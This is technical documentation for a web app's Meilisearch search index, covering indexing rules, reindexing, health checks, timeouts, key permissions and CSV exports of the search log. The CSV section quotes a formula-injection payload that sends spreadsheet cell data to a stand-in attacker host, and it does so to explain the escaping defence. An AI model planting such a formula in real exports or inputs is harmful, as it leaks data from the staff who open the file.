# Search index

What may be put in the search index, how its Meilisearch settings are applied, how documents are rebuilt, and how the search page uses that index when Meilisearch is configured.

> **Status:** index rules, settings sync, reindex, the Meilisearch query path for `/search` and `/search/results`, a database fallback when Meilisearch is unreachable, a health check (in the ACP and as a command), and a CI job that runs the search tests against a real Meilisearch are in place. A queued rebuild and a zero-downtime index swap are not built yet.

## What is listed

`SEARCH_DRIVER=database` (the default) does not talk to Meilisearch. Scout stays on its null engine, so saving a record does not try to reach one, and the search page uses case-insensitive `LIKE` queries. `SEARCH_DRIVER=meilisearch` is the only value that indexes and searches Meilisearch. `MEILISEARCH_HOST` and `MEILISEARCH_KEY` are server-side. The key is one limited to what the app needs (see [Keys](#keys)), not the master key, and it is never sent to the browser.

Four indexes, and a record is in one only when a guest could already open it:

- **Blogs** (`blogs`). A published post, or a scheduled post whose time has arrived. A draft, an archived post, and a scheduled post that is still in the future stay out. A scheduled post is saved while its time is still ahead, so nothing says to index it when the time comes: the scheduler's `PublishDueBlogs` job does, every minute. It makes each post whose time has come a published one (dated the time it was scheduled for), and saving it is what sends it to the index. It needs the scheduler and a queue worker, like the other timed jobs ([the queue](redis.md#the-queue)). A visit to the blog, to a post or to the posts in the admin area still publishes what is due (`Blog::publishDue()`), so a site with no scheduler publishes on time when somebody looks, but its search finds a due post only after that.
- **Forum threads** (`forum_threads`). A published thread, including the text of its visible replies. A thread that is not published stays out, and so does a reply that is held or deleted. Boards are public, so there is no permission to apply. A board that later requires one is excluded in `ForumThread::shouldBeSearchable()`.
- **FAQs** (`faqs`). A published question, with its category's name.
- **Products** (`products`). A product that is for sale. An archived product stays out. The shop uses the same rule. Products are not shown on the global search page yet.

Saving a record that stops qualifying removes its document. A new or edited reply asks for the thread's document again, once an engine is in use. Taking down a member's posts in bulk (see [moderation.md](moderation.md)) skips those model events, so the clean-up removes the unpublished threads from the index and rebuilds every other thread that lost a reply.

**Deleting a board, a category, a FAQ category or a member takes documents with it.** The database removes the threads of a board (and of every board of a category), the questions of a FAQ category, and the threads and blog posts a member wrote, by `ON DELETE CASCADE`, and it runs no model event for a row it removes, so Scout was never told and the documents stayed in the index for good, with the title and the words of whatever had been written. A search is read back from the database, so a document left over did not show as a link to nothing; it was counted in the total (a page could come up short, and the pages could run past the last result), the health card said the index held more documents than it should, and a deleted member's words stayed in Meilisearch. Now the model finds the keys first, in `deleting`, while the rows exist (`CascadedDocuments::before()`), and asks the index to forget them once the deletion has happened (`after()`), 500 documents at a time, as a queued job per batch when `SCOUT_QUEUE` is on, which is the default with Meilisearch. Asking afterwards means a deletion that is called off, or that fails, takes nothing out of the index. A member's deletion also makes the thread of somebody else again when its document holds one of that member's visible replies (a held reply was never in it), so their words are gone from it. If Meilisearch cannot be reached the failure is reported and the deletion stands; the health card then counts the documents that are left, and `metaforger:search:reindex` puts it right. With the database search none of this runs, and no query is made for it.

**Renaming a member, a brand or a FAQ category sends the documents that carry the name again.** A document holds the name of something else: the nickname of whoever wrote a thread or a blog post (`author`), the brand of a product (`brand`), the category of a FAQ (`category`). It is made from the rows when it is sent, so changing the name changes a row nobody asks the index about, and the documents kept the old one: a search for the new nickname found none of that member's threads, and the old one kept finding threads it no longer named. Now saving a member with a new nickname (their own profile, or the admin), a brand or a FAQ category with a new name asks for the documents of their threads and blog posts, of the products of the brand, or of the questions of the category (`CascadedDocuments::refresh()`). The rename itself only reads their keys; `RefreshSearchDocuments` sends them, 100 to a job, once the request's transaction has been committed, so a member with thousands of threads is many short jobs and not one long one (the same shape as the notifications to many members in [notifications.md](notifications.md)). A thread or a product that is no longer listed (unpublished, archived) is left out, and nothing is asked for a change that is not a name (an email, a slug, a description). Deleting a brand leaves its products without one by `ON DELETE SET NULL`, which is no model event either, so the keys are found first and the documents are sent again without the brand once it is gone. A queue that will not take the job is reported and the rename stands; `metaforger:search:reindex` puts it right. With the database search nothing is asked, queued or looked up.

The words stored are plain text, and a document stops at 8,000 characters. Which words depends on what the field holds. A rich-text body (a blog post, the replies of a thread) is stored as HTML with its characters as entities, so its words are what a reader of the page gets: `Don't`, not `Don&#039;t` (a search for *don't* has to find it, and one for *039* must not), and the last word of a paragraph is not joined to the first of the next (`SearchText::html()`, which uses `App\Support\Text\PlainText`). A field that holds text as it was typed (an FAQ answer, a product description, a blog excerpt, a thread's excerpt, which is made as text when the thread is) keeps it, with only its tags and its extra space taken out (`SearchText::plain()`): an `&amp;` in an FAQ answer is on the page as it is typed, so it is indexed as it is, and a search for *amp* finds it. A document made before this was fixed has the old text until it is made again: `php artisan metaforger:search:reindex` ([Upgrading](upgrading.md#stored-text)).

The database search reads the same words, and for a blog post they are kept in a column of their own. `blogs.body_text` is made by the model from the body (`Blog::booted()`, with `PlainText`) whenever the body is saved, and saving something else (a title, a status, a view counted) leaves it as it was. So a search for *don't* finds `Don&#039;t panic`, one for *panic tom* finds the end of one paragraph and the start of the next, and *https*, *href*, *noopener*, *blockquote*, *039* or *amp* find nothing in a post whose words do not say so: the database search used to look for the term in the HTML itself, so those found every post with a link or a quote, with nothing to mark. What is shown of a result is marked from the same words, and a term with an apostrophe, a quote or an ampersand (`don't`, `Tom & Jerry`) is marked as well. The column is not sent with the post (`$hidden`). `content:sanitize` keeps it too, but anything else that writes `blogs.body` around the model, a raw `UPDATE` in a migration or a script, has to write `body_text` as well, or a search reads the old words until the post is saved again. A thread is searched by its title, its excerpt (text from the moment the thread is made) and its starter's nickname, and an FAQ by what was typed, so neither has a column like it.

The replies of a forum keep theirs the same way (`forum_posts.body_text`, made by `ForumPost::booted()`), and the search of a board (the box on a board's page, which reads the database whatever the search driver is) looks there, so *don't* finds a reply that says it and *href* finds nothing that does not. The Tebex package list does the same with a package's description (`tebex_packages.description_text`, made by `TebexPackage::booted()`).

**What is typed is letters, not a pattern.** In a `LIKE`, `%` is "anything" and `_` is "any one character", so a search for *100%* used to find everything with *100* in it, one for *_* found every row, and *a_b* found *axb*. Where the text was escaped, it was escaped with a backslash, which MySQL and PostgreSQL take as the escape character without being told and SQLite does not, so on SQLite a search for *a_b* found nothing. `App\Support\Search\LikePattern` escapes `%`, `_` and the escape character itself with `!`, and names it in the statement (`lower(column) like lower(?) escape '!'`), which every database takes the same way; case still does not matter. It is used by the site search and its ranking, the board search, the mention list, the blog list, the shop (products and Tebex packages), the member directory, the support desk (the member's and the agent's), the admin member pickers and every list in the admin area that has a search box (members, the audit log, blog posts, reported comments, the forum reports, products, orders, reviews, coupons, gift cards, Tebex packages, invoices, webhook calls, the API token log, the Trust & Safety lists and the search analytics). A new search that reads what a person typed goes through `LikePattern` too, not `whereLike`; `tests/Feature/Search/SearchTermsAreLettersTest.php` (the public pages) and `AdminSearchTermsAreLettersTest.php` (the admin area) are where it is added. Meilisearch is not affected: it does not read a pattern.

## Searching

With `SEARCH_DRIVER=meilisearch`, `/search` (header JSON) and `/search/results` (Inertia page) read the blogs, forum threads and FAQs indexes through Scout. The response shape matches the database path (grouped items, per-group pagination, type filters, website-section gating, `<mark>` highlights). Forum reply text can match on Meilisearch because it is stored on the thread document; the database path still only matches title, excerpt and author.

With `SEARCH_DRIVER=database`, those endpoints keep using `LIKE` as before.

If Meilisearch cannot be reached while the driver is set to `meilisearch` (connection failure, a call that is not answered within `SEARCH_TIMEOUT` seconds ([When Meilisearch does not answer](#when-meilisearch-does-not-answer)), or HTTP 404 / 408 / 502 / 503 / 504), `GlobalSearchService` logs one warning, opens a short circuit (`SEARCH_MEILISEARCH_CIRCUIT_SECONDS`, default 60), and serves the database path for that whole request. While the circuit is open, later searches skip Meilisearch entirely so the warning is not repeated every hit. Auth and misconfiguration errors (HTTP 401 / 403) and other unexpected failures still fail loudly. Artisan sync and reindex stay fail-loud; they do not fall back.

## Index settings

Settings live in code (`App\Support\Search\SearchIndexSettings`) and in `config/scout.php`, keyed by model class so the index name comes from each model's `searchableAs()` (including `SCOUT_PREFIX` when set). Each index lists its searchable attributes in ranking order, turns typo tolerance on, and leaves filterable and sortable attributes empty (visibility is decided when a document is written, not at query time).

With Meilisearch running and `SEARCH_DRIVER=meilisearch`, apply them:

```bash
php artisan metaforger:search:sync
```

That command only pushes settings. It does not import documents. With `SEARCH_DRIVER=database` it refuses and says so.

## Rebuilding documents

To flush each index and import every record that may be listed:

```bash
php artisan metaforger:search:reindex
```

Settings are applied first (same as sync). Pass `--skip-sync` to import only, or `--chunk=100` to change the batch size. Import runs in-process; a queued rebuild and a zero-downtime index swap are not built yet. With `SEARCH_DRIVER=database` the command refuses and says so.

**It waits, and says whether Meilisearch did it.** Meilisearch answers an update at once, does it afterwards, and may then refuse it (a document it cannot take, say). So the rebuild notes **where it began** (the number of the first Meilisearch task it will cause, before it sends anything), sends everything, waits until Meilisearch has finished the updates for these indexes, and counts as **done** only if none of them, from where it began, was refused:

- All accepted: it prints that Meilisearch finished and refused nothing, and records the time ("Documents last rebuilt" on the health card).
- Something refused: it fails (exit 1), says how many were refused and why the first was, and **does not record the rebuild as done**. The health card counts the refusals from the same point, so they stay in view until a rebuild that is accepted.
- Not finished within the time: it fails and says so (Meilisearch carries on; `metaforger:search:health` shows when it has, and whether it refused anything). The time is `SEARCH_REINDEX_WAIT` seconds (default 120); `--wait=300` gives a large index longer.
- `--wait=0` does not wait: it sends the rebuild and returns, and says the rebuild is **not recorded as done**, since it does not know. Where it began is still noted, so the health card shows what Meilisearch refuses of it.

Where the rebuild began is a task number and not a time, because the app's clock and Meilisearch's can differ and a time is only kept to the second: an update refused after the command finished is still the rebuild's, however long the command took.

To know all this the key has to be allowed to read tasks (`tasks.get`, see [Keys](#keys)). A key that cannot makes the rebuild stop before it sends anything and say so; `--wait=0` rebuilds without it.

A bulk import only loads rows that already qualify (published blogs and due scheduled posts, published threads, published FAQs, active products).

## Checking on it

**Admin → System settings** has a **Search** card, and `php artisan metaforger:search:health` says the same on the command line. They ask Meilisearch (waiting no longer than `SEARCH_HEALTH_TIMEOUT` seconds, default 3, for any answer) and report:

- whether it is **reachable**, which **version** it is, and when the settings were last pushed and the documents last rebuilt (noted by `metaforger:search:sync` and `metaforger:search:reindex`);
- for each index, **how many documents it holds against how many the database says it should** (counted the way a reindex would), and whether its **settings are the coded ones**. Anything else you changed on the server, such as stop words or synonyms, is left alone;
- how many **updates Meilisearch refused** since the last rebuild began (so the rebuild's own are among them, however long the command took), and why the first was;
- whether search is **on the database for a moment** after a failure (the circuit in [Searching](#searching)).

Each problem comes with the command that puts it right:

| It says | Run |
|---|---|
| No index exists yet, or a named one does not | `php artisan metaforger:search:reindex` |
| A count is off (a post saved while Meilisearch was down, or imported by a script) | `php artisan metaforger:search:reindex` |
| Settings are not the coded ones | `php artisan metaforger:search:sync` |
| It cannot be reached | Check `MEILISEARCH_HOST` and that Meilisearch is running. Search is on the database meanwhile. |
| It needs a key, or refused the key | Check `MEILISEARCH_KEY` and the [key's permissions](#keys). |

The page asks for the report **after it is shown** (a deferred prop), so a slow or silent host cannot hold up the settings; **Check again** asks once more. A Meilisearch that is still working through updates is noted and its count is not judged until it is done. With `SEARCH_DRIVER=database` the card says Meilisearch is not in use.

The command exits **0** when all is well (or nothing is in use) and **1** when something needs attention, so a deploy script can stop on it. `--json` prints the report as JSON with the same exit code. Nothing in the report ever contains the key, and the check only reads.

## Keys

Meilisearch answers a request with no key as `401`, and a key that is not valid, **or one that may not do what was asked**, as `403 invalid_api_key` in the same words, so the health check can only say "not valid, or may not do something the app needs".

The app indexes, sets settings, searches and reads statistics, so a key that only searches (such as Meilisearch's *Default Search API Key*) is not enough. Rather than the master key, make a key with these actions, which the live tests (below) check is all the app uses on Meilisearch 1.12:

```bash
curl -X POST "$MEILISEARCH_HOST/keys" \
  -H "Authorization: Bearer $MEILI_MASTER_KEY" \
  -H "Content-Type: application/json" \
  --data '{
    "name": "MetaForger",
    "description": "Search, index and settings for the app",
    "actions": ["search", "documents.add", "documents.delete", "indexes.create", "indexes.get", "indexes.delete", "settings.get", "settings.update", "tasks.get", "stats.get", "version"],
    "indexes": ["*"],
    "expiresAt": null
  }'
```

Put the `key` it answers with in `MEILISEARCH_KEY`. If the site uses `SCOUT_PREFIX`, `indexes` can be `["<prefix>*"]`. `tasks.get` is what lets a rebuild wait for Meilisearch and say whether it was accepted (without it the rebuild stops before it sends anything, unless it is run with `--wait=0`), and what lets the health card count refused updates. Without `version` only the card changes: it shows the version as unknown. Meilisearch's *Default Admin API Key* also works, but it can do everything, including manage keys.

## When Meilisearch is down

**Searching** keeps working: the page falls back to the database (see [Searching](#searching)).

**Saving** keeps working too, because with `SEARCH_DRIVER=meilisearch` Scout indexes a record **on the queue** (`SCOUT_QUEUE` is on unless it is set to `false`; with the database driver there is nothing to index, so it is off). The save returns at once and the job waits for Meilisearch (at most `SEARCH_CONSOLE_TIMEOUT` seconds a call, 30 by default); if it gives up, it ends in the failed jobs. This needs a queue worker running, the same one that sends email (`php artisan metaforger:queue work`, or `listen` while developing), and a record is in the index only once the worker has run its job. Without a worker the records are stored and the jobs wait, and the health card shows the documents that are missing. With `QUEUE_CONNECTION=sync` a job runs inside the request, which is the same as not queueing.

With **`SCOUT_QUEUE=false`** Scout indexes a record while the request that saved it is handled, so with Meilisearch down the post, FAQ, product or forum reply **is stored and then the request fails** with a connection error. That reaches a member posting a reply as much as an editor publishing a post. The health card notes it while indexing is not on the queue.

Either way, anything saved while Meilisearch was down is missing from the index afterwards. The health card shows the count that is off, and `php artisan metaforger:search:reindex` puts it right. The rebuild sends the documents itself, whatever `SCOUT_QUEUE` says: queued, it would be waiting for Meilisearch to finish what had not been sent, and would say the rebuild was done while the documents were still waiting for a worker.

## When Meilisearch does not answer

A Meilisearch that is down usually refuses the connection at once. One that is **stuck** (out of memory, a disk that has stopped, a firewall that drops packets and does not refuse them) takes the connection and says nothing, and that was worse: Scout's client had no limit on how long it waited, so a request that searched waited for as long as Meilisearch stayed silent and kept a PHP worker the whole time. Searches are made on web requests, so a busy site ran out of workers in seconds. The circuit in [Searching](#searching) could not help, because it opens when a call **fails**, and a call that does not end does not fail. Measured against a server that accepted the connection and never answered: the call was held for the 40 seconds the server was kept, and would have been for ever.

Every call to Meilisearch now has a limit:

| Setting | Default | What it limits |
|---------|---------|----------------|
| `SEARCH_TIMEOUT` | 5 | Seconds to wait for an answer on a **web request**: a search, or a save with `SCOUT_QUEUE=false`. An answer takes milliseconds, and every second of waiting is a PHP worker held. |
| `SEARCH_CONSOLE_TIMEOUT` | 30 | The same for a **queue worker** or an **artisan command** (indexing on the queue, `metaforger:search:reindex`). What they send can be big (a rebuild sends 500 documents in one call unless `--chunk` says otherwise), and nobody is waiting on them. A worker stops a job after 60 seconds ([redis.md](redis.md#the-queue)), so this stays below that. |
| `SEARCH_CONNECT_TIMEOUT` | 2 | Seconds to make the connection, for both. |

`SEARCH_HEALTH_TIMEOUT` (3) is the health card's own and is not changed. `0` in any of them waits for ever, as before.

A call that runs out of time fails like any call that cannot be answered, with the exception the circuit already counts as "unreachable": **that search is served from the database, the circuit opens for `SEARCH_MEILISEARCH_CIRCUIT_SECONDS`, and the searches after it do not wait for a host that is not answering.** Searches that began before the circuit opened each wait up to `SEARCH_TIMEOUT` seconds, so five seconds is the most a visitor waits, once. A save with `SCOUT_QUEUE=false` fails after the same time with a connection error, as it does when the connection is refused. A queued indexing job fails after `SEARCH_CONSOLE_TIMEOUT` seconds, and is tried again like any failed job.

If your Meilisearch is far away and a rebuild's calls are cut off, raise `SEARCH_CONSOLE_TIMEOUT`. Do not raise `SEARCH_TIMEOUT` to cure it: that is the one a visitor waits for.

Not measured against a real stuck Meilisearch (the live test needs one that answers): 5, 30 and 2 are choices, not figures from a measurement.

## Deploying

- **Self-hosted:** `docker compose --profile search up -d meilisearch` runs the version this app is tested against (`getmeili/meilisearch:v1.12`, in `compose.yaml`). Set a master key of at least 16 bytes (`MEILI_MASTER_KEY`: Meilisearch will not start in production without one), make the key above, and keep the data volume. The index is a copy of what is in the database, so the simplest upgrade or recovery is to start with an empty Meilisearch and run `metaforger:search:sync` and then `metaforger:search:reindex`.
- **Meilisearch Cloud:** use the project's URL as `MEILISEARCH_HOST` and a key made as above (its *Default Admin API Key* works, with the caveat in [Keys](#keys)). Run `metaforger:search:sync` and `metaforger:search:reindex` once.
- Keep a queue worker running (`php artisan metaforger:queue work`, under Supervisor in production, see [The queue](redis.md#the-queue)): with Meilisearch, saving a record indexes it on the queue (see [When Meilisearch is down](#when-meilisearch-is-down)).
- Run `metaforger:search:health` in a deploy script, and `metaforger:search:reindex` again if it says a count is off.

## The search log and its two files

Every search made through `/search` that is at least `SEARCH_QUERY_MIN_LENGTH` characters long (two by default) is logged: what the visitor typed, trimmed and in lower case, cut at 255 characters, with how many results there were (`SEARCH_QUERY_RETENTION_DAYS` is how long a row stays, see [configuration.md](configuration.md)). A daily job adds the last `SEARCH_QUERY_AGGREGATION_WINDOW_DAYS` days up into one row for each term. Admin → Search analytics (`search.acp.view`) shows both and offers them as two CSV files: **every search** (term, results returned, when; newest first, narrowed by the term and the dates on the page) and **every term** (searches, searches with no result, the share that had a result, which the file and the page call *Click-Through Rate* although nothing counts clicks, average results, when it was last searched; the most searched first).

- **They are written as they are read, a thousand rows at a time.** A busy site logs hundreds of thousands of searches in the 90 days it keeps them, and the file used to be built from every row held in memory first: 158 MB at 100,000 searches, so past PHP's default limit the download ended in a fatal error. Now the log of searches takes the same memory at any size (4 MB at a million searches in an in-memory SQLite database, 21 seconds, one query for each thousand rows), and the list of terms a few bytes for each term (15 MB at 200,000 terms, against 39 MB for 20,000). The log is read from the newest row backwards, each page starting after the last row of the one before (by time and id); the terms are read as a list of ids in the order of the file, then by those ids, because the daily job rewrites their counts and a page that began at a count could miss or repeat a term. A term the job removes while the file is made is left out.
- **A cell that a spreadsheet would run is made text.** Anybody can search for anything, and the words are written into a file that staff open in Excel, LibreOffice or Sheets, which run a cell that starts with `=`, `+`, `-` or `@` (or a tab or carriage return) as a formula: `=HYPERLINK("https://evil.example/?"&A1,"click")` is a search like any other (CWE-1236). `App\Support\Csv\CsvCell::text()` puts an apostrophe in front of such a cell, which makes it text and which Excel does not show. A search that starts with `-` (`-5 degrees`) gets one too; anything else is written as it was typed. Use it for any CSV that is made from what somebody else typed: the summary column of `export.csv` in a member's data export goes through it too (their own comment, post or ticket subject, the name of one of their keys, and a moderator's reason, which somebody else wrote).
- **Quotes follow RFC 4180.** A quote inside a cell is doubled and there is no backslash escape (`fputcsv`'s default escape character writes `a\"b` with the quote *not* doubled, and a reader then ends the cell there and puts the rest in the next one; PHP 8.4 also deprecates leaving it at the default). Every line of every CSV the app makes is written by `App\Support\Csv\CsvRow::write()` (the two analytics files and `export.csv` in a member's data export, which used the default until then and wrote a comment with `\"` in it as a broken row), so there is one place where this is decided.
- **The daily job has to finish in a minute.** It runs at 00:30 on the queue, so it needs a worker (see [The queue](redis.md#the-queue)), and a worker stops a job after 60 seconds. The database adds the searches up in one `GROUP BY term` statement, a thousand terms are written to `search_query_aggregates` in one upsert, and one `DELETE ... WHERE NOT EXISTS` removes the terms nobody searched for in the window: 1.5 seconds at 63,000 terms on MariaDB, where it used to take 99, so that a site with more than about 37,000 different searches in a month would not have got to the end (an estimate; [performance.md](performance.md#pages-that-grow-with-the-data)).

## Not built

- Queued rebuild and zero-downtime index swap.
- A rebuild counts refusals from where it began up to a page of 100 (it says "100 or more" past that), and any refusal of an index since it began counts, including one for a post somebody saved while it ran.
- Telling anybody when the health check finds a problem (it shows on the System page and in the command; nothing is sent).
- Products on the global search page.
- Documents that were left by a deletion made before this (a board, a category, a FAQ category or a member) are not found one by one: the health card shows the count that is off, and a rebuild flushes them with everything else. The same goes for a name changed before this: a document carries the old one until it is made again or the index is rebuilt.
- A rename that is made without the model (a raw `UPDATE` of `users.nickname`, `brands.name` or `faq_categories.name` in a migration or a script) asks for nothing, as the other changes made around the model do not: run `metaforger:search:reindex` after one.
- Renaming something else that a document names. A thread does not carry the name of its board, and a product does not carry its category or tags, so there is nothing to send for those.

## Testing

`tests/Feature/Search/SearchIndexTest.php` uses Scout's collection engine: a draft, an unpublished thread, an unpublished FAQ, an archived product and a held reply are left out, unpublishing a post removes its document, and taking down a member's posts removes their threads and reply text from the index.

`tests/Feature/Blog/PublishDueBlogsTest.php` saves a scheduled post while its time is ahead, lets the time pass and runs the job: the post is published as of the moment it was scheduled for and its document is sent, once, and one that is not due is not published or sent. It also checks that 250 due posts are read as 100, 100 and 50, that the posts that are not due are not read at all, that the scheduler queues the job every minute, and that the blog, a post, the feed and the admin area still publish what is due.

`tests/Feature/Search/CascadedDocumentsTest.php` uses an engine that keeps the documents it is given (Scout's collection engine reads the database, so it cannot show one that is left over): deleting a board, a category, a FAQ category or a member leaves in the index only what belongs to somebody else, a thread of another member is made again without the deleted member's replies (and not for a reply that was held), 1,200 documents are asked for as 500, 500 and 200, with the queue on each batch is a job that a worker can run from the keys alone, a failure is reported without undoing the deletion or stopping the next batch, a deletion that is called off takes nothing out, and with the database search no query looks for documents.

`tests/Feature/Search/RefreshedDocumentsTest.php` uses the same engine (`tests/Support/KeepingSearchEngine.php`): changing a member's nickname (on their profile too) sends their published threads and blog posts again with it and nobody else's, renaming a brand or a FAQ category does the same for its products and questions, an unpublished thread, an archived product and an unpublished question stay out, an email, a slug, an order or a description asks for nothing, a member with nothing in the index queues nothing, deleting a brand sends its products again without the name (and not when the deletion is called off), 250 documents are queued as 100, 100 and 50 after the commit and reach the engine only when the workers have run the jobs, a key that is queued twice is sent once, a row that is gone or no longer listed is left out, a queue that will not take the job is reported without undoing the rename, and with the database search nothing is queued and no query looks for documents.

`tests/Feature/Search/SyncSearchIndexSettingsCommandTest.php` checks that sync refuses the database driver and pushes settings for every index when Meilisearch is configured (through a fake engine, without a live server).

`tests/Feature/Search/ReindexSearchCommandTest.php` checks that reindex refuses the database driver, flushes each index, imports only searchable rows, and can skip settings with `--skip-sync`. `ReindexSearchCommandTasksTest.php` checks what it does about Meilisearch's tasks, against a stand-in that answers as the real engine does: where it began is noted before it sends anything, it is done only when its updates were all accepted, a refusal fails it and is not recorded as done, a refusal that comes after the command has sent everything still fails it, refusals from before it are not its own, what it does when Meilisearch has not finished in time, with `--wait=0`, and with a key that cannot read tasks. `SearchTasksTest.php` checks the task code itself (including that Meilisearch's `total` ignores where a page starts, so what comes back is what is counted).

`tests/Feature/Search/GlobalSearchMeilisearchTest.php` runs the search page and header JSON with `SEARCH_DRIVER=meilisearch` backed by Scout's collection engine: cross-group results, unpublished exclusion, type filters, pagination, reply-text highlights and disabled website sections.

`tests/Feature/Search/SearchHealthTest.php` runs the health check through the real Meilisearch client and a stand-in that answers by path (`tests/Support/FakeMeilisearch.php`): a healthy engine, one that cannot be reached or stops answering, a missing key, a key that is refused, fresh installs and missing indexes, each way the settings can differ (and what Meilisearch adds that is not a difference), document counts that are off (singular and plural), an index still updating, refused updates and the time they are counted from, an open circuit, the record of the last sync and rebuild, and that no message ever carries the key. `SearchHealthCommandTest.php` covers the command (output, `--json`, exit codes), `SearchIndexStateTest.php` and `SearchIndexStateThatCannotBeKeptTest.php` the record of the last sync and rebuild (written only by a command that did its work, and never failing one), and `tests/Feature/Admin/SystemSearchHealthTest.php` the card on the System page (deferred, never holding the page up, no more permission than the page needs).

`tests/Live/Meilisearch/MeilisearchLiveTest.php` runs against a **real Meilisearch** and is what the CI `search (Meilisearch 1.12)` job runs: the settings Meilisearch ends up with, only what a guest can open being listed, a title ranking above a body, which typos are forgiven (and that a word under four letters forgives none), what leaves the index on unpublish and delete, a held reply never reaching a thread's document, the search page reading the index (with a typo only Meilisearch would forgive) and falling back to the database when it is unreachable, a save during an outage failing in the request and succeeding on the queue, the health check noticing a missing document, changed settings, no index, a wrong key and no key (and putting each right with the command), and a rebuild that Meilisearch refuses (an index whose primary key the documents do not have) failing, not being recorded as done, and the health check showing what it refused until a good rebuild; a key with only the actions listed in [Keys](#keys) doing everything the app does, while one without `settings.update` is refused and one without `tasks.get` cannot wait for a rebuild but can rebuild with `--wait=0`. These are in `tests/Live/Meilisearch`, which `php artisan test` does not run; they skip themselves unless `MEILISEARCH_LIVE_HOST` and `MEILISEARCH_LIVE_KEY` are set, and each run uses its own index prefix and removes its indexes. To run them locally:

```bash
docker compose --profile search up -d meilisearch
MEILISEARCH_LIVE_HOST=http://127.0.0.1:7700 MEILISEARCH_LIVE_KEY=<the master key> php artisan test tests/Live/Meilisearch
```

`tests/Unit/Search/MeilisearchCircuitBreakerTest.php` and `tests/Feature/Search/GlobalSearchMeilisearchFallbackTest.php` cover the open circuit, which failures trigger fallback, and a throwing Scout engine that still returns database-shaped results with a single warning.

`tests/Feature/Search/MeilisearchCallTimeoutTest.php` listens on a local port and never answers (the operating system accepts the connection, then nothing is said, as a stuck server does): the client fails after the limit and not before it, with the host, key and agent Scout would have sent, and the search page is then served from the database with the circuit open. The limits are read off the client Scout's engine is given before any call is made, so a client with no limit fails the test and does not hang it.
